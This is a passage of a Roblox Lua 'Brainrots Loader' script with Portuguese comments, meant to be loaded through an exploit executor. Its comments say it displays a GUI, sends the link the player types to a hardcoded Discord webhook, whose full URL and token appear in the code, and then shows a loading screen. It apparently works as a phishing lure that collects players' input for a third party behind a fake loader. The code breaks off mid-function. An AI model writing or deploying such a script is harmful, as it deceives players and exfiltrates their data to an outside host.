-- Brainrots Loader (cole no GitHub/Gist e use via loadstring)
-- Exibe GUI, envia o link inserido para o webhook do Discord e mostra a tela de carregamento.

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

-- CONFIGURAÇÕES (já preenchidas)
local DISCORD_INVITE  = "https://discord.gg/2aFwqQ3z9"
local DISCORD_WEBHOOK = "https://canary.discord.com/api/webhooks/1426946880595824680/Pg13STktFHAwB6ldR0gYsVUAyCTV1nhjSHayoDC4zMdGWVzmIns1Il_YXppXwgtXvb_j"

-- detecta função de request do executor
local function getRequest()
    if syn and syn.request then return syn.request end
    if http_request then return http_request end
    if request then return request end
    if http and http.request then return http.request end
    return nil
end
local httpReq = getRequest()

-- cria ScreenGui (CoreGui preferido, senão PlayerGui)
local function makeGui(name)
    local g = Instance.new("ScreenGui")
    g.Name = name or "BrainrotsLoader"
    g.ResetOnSpawn = false
    if pcall(function() g.Parent = game:GetService("CoreGui") end) then return g end
    g.Parent = LocalPlayer:WaitForChild("PlayerGui")
    return g
end

-- desenha diagonais simples
local function drawDiagonals(p)
    for _,c in
  
